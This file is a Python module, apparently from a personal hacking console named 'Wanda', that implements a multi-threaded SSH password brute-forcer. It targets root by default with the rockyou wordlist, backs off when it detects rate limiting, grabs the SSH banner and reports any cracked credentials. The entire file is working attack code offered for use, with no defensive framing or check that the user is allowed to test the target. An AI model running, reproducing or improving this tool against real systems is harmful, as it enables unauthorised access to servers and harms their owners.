# Wanda — personal hacking console
# Created by Saintpeters11 (@Saintp304)
# github.com/saintp304/wanda  ·  © 2026
# MIT license — keep this credit in all copies or derivatives

# modules/cred_ssh_brute.py — REPLACE. Parallel workers, backoff, smart stop.
import threading
import time
import logging
from logging import NullHandler
from paramiko import SSHClient, AutoAddPolicy, AuthenticationException, ssh_exception

from core.colors import C, module, info, found, warn, err, success, divider

MODULE_INFO = {
    "name": "cred_ssh_brute",
    "category": "creds",
    "description": "SSH brute — parallel workers, rate-limit backoff, smart stop",
    "author": "Saintpeters11 (@Saintp304)",
}
OPTIONS = {
    "RHOST": None,
    "RPORT": "22",
    "USER": "root",
    "WORDLIST": "/data/data/com.termux/files/home/rockyou.txt",
    "DELAY": "0.3",
    "MAX_ATTEMPTS": "5000",
    "THREADS": "4",
    "RETRY_ON_LIMIT": "yes",
    "STOP_ON_FOUND": "yes",
    "BANNER": "yes",
}
REQUIRED = ["RHOST", "USER", "WORDLIST"]

_lock = threading.Lock()
_state = {
    "found": False,
    "rate_limited": 0,
    "attempts": 0,
    "hits": 0,
    "stop": False,
    "current_delay": 0.3,
}


def _try_one(host, port, user, password, findings):
    if _state["stop"]:
        return False
    client = SSHClient()
    client.set_missing_host_key_policy(AutoAddPolicy())
    try:
        client.connect(host, port=int(port), username=user, password=password,
                       banner_timeout=60, timeout=10, allow_agent=False,
                       look_for_keys=False)
        with _lock:
            found(f"Username - {user} and Password - {password} found.")
            _state["found"] = True
            _state["hits"] += 1
            if findings:
                findings.add_cred(user, password, host, service="ssh")
            if _state.get("stop_on_found"):
                _state["stop"] = True
        return True
    except AuthenticationException:
        return False
    except ssh_exception.SSHException as e:
        msg = str(e).lower()
        if "rate" in msg or "too many" in msg or "no more authentication" in msg:
            with _lock:
                _state["rate_limited"] += 1
                if _state["rate_limited"] <= 3:
                    warn(f"SSH rate limit detected (#{_state['rate_limited']})")
        return False
    except Exception:
        return False
    finally:
        try:
            client.close()
        except Exception:
            pass


def _banner(host, port):
    """Grab SSH banner without authenticating."""
    import socket
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(5)
        s.connect((host, int(port)))
        data = s.recv(256).decode("utf-8", "ignore").strip()
        s.close()
        return data
    except Exception:
        return ""


def _worker(host, port, user, queue, findings):
    """Pull passwords from queue and try them."""
    while not _state["stop"]:
        try:
            password = queue.get(timeout=2)
        except Exception:
            return
        if password is None:
            return
        with _lock:
            if _state["attempts"] >= _state["max_attempts"]:
                _state["stop"] = True
                return
            _state["attempts"] += 1
            _state["current_delay"] = _state.get("delay_adj", _state["base_delay"])

        # backoff check
        if _state["rate_limited"] > 2:
            wait = min(60, 10 * _state["rate_limited"])
            warn(f"backoff sleeping {wait}s")
            time.sleep(wait)
            with _lock:
                _state["rate_limited"] = 0

        _try_one(host, port, user, password, findings)
        time.sleep(_state["current_delay"])
        queue.task_done()


def run(options, findings=None):
    logging.getLogger("paramiko.transport").addHandler(NullHandler())
    host = options["RHOST"]
    port = options["RPORT"]
    user = options["USER"]
    wordlist = options["WORDLIST"]
    delay = float(options.get("DELAY", "0.3"))
    max_attempts = int(options.get("MAX_ATTEMPTS", "5000"))
    threads = max(1, min(16, int(options.get("THREADS", "4"))))
    retry = options.get("RETRY_ON_LIMIT", "yes").lower() == "yes"
    stop_on_found = options.get("STOP_ON_FOUND", "yes").lower() == "yes"

    module("SSH BRUTE FORCE")
    info(f"Target: {host}:{port}  |  user: {user}")
    info(f"Wordlist: {wordlist}")
    info(f"Delay: {delay}s  |  Threads: {threads}  |  Max attempts: {max_attempts}")

    # banner grab
    if options.get("BANNER", "yes").lower() == "yes":
        b = _banner(host, port)
        if b:
            info(f"Banner: {b[:100]}")

    try:
        with open(wordlist, "r", encoding="latin-1") as fh:
            passwords = [l.strip() for l in fh if l.strip()][:max_attempts]
    except Exception as e:
        err(f"wordlist error: {e}")
        return

    if not passwords:
        err("wordlist empty")
        return

    info(f"loaded {len(passwords)} passwords from wordlist")

    _state.update({
        "found": False,
        "rate_limited": 0,
        "attempts": 0,
        "hits": 0,
        "stop": False,
        "base_delay": delay,
        "delay_adj": delay,
        "max_attempts": max_attempts,
        "stop_on_found": stop_on_found,
    })

    import queue as _q
    q = _q.Queue()
    for p in passwords:
        q.put(p)

    workers = []
    for _ in range(threads):
        t = threading.Thread(target=_worker, args=(host, port, user, q, findings), daemon=True)
        t.start()
        workers.append(t)

    start = time.time()
    for t in workers:
        t.join()
    elapsed = time.time() - start

    divider()
    if _state["hits"] > 0:
        success(f"SSH brute found {_state['hits']} credential(s) in {_state['attempts']} attempts ({elapsed:.1f}s)")
    elif _state["stop"]:
        warn(f"SSH brute stopped after {_state['attempts']} attempts")
    else:
        info(f"SSH brute done — {_state['attempts']} attempts, no matches ({elapsed:.1f}s)")